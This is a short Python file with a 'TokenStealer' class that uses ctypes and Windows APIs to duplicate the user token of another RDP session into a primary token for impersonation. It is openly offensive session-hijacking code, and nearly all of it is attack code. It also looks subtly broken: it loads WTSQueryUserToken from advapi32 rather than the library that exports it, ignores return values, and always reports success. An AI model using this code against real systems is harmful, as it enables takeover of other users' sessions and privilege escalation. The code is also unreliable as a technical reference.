import ctypes
from ctypes import wintypes

class TokenStealer:
    def __init__(self):
        self.kernel32 = ctypes.windll.kernel32
        self.advapi32 = ctypes.windll.advapi32

    def steal_session_token(self, target_session_id):
        """Duplicates the token from the target RDP session."""
        print(f"[*] Attempting to steal token from session ID: {target_session_id}...")
        try:
            # Standard Windows privilege constants
            TOKEN_DUPLICATE = 0x0002
            TOKEN_QUERY = 0x0008
            TOKEN_ASSIGN_PRIMARY = 0x0001
            TOKEN_ALL_ACCESS = 0xF00FF
            
            # WTSQueryUserToken API call
            token_handle = ctypes.c_void_p(0)
            self.advapi32.WTSQueryUserToken(
                target_session_id,
                ctypes.byref(token_handle)
            )
            
            # Duplicate the token to get primary token
            duplicated_token = ctypes.c_void_p(0)
            self.advapi32.DuplicateTokenEx(
                token_handle,
                TOKEN_ALL_ACCESS,
                None,
                2,  # SecurityImpersonation
                1,  # TokenPrimary
                ctypes.byref(duplicated_token)
            )
            
            print(f"[+] Token successfully stolen from session {target_session_id}!")
            return duplicated_token
        except Exception as e:
            print(f"[-] Token steal failed: {e}")
            return None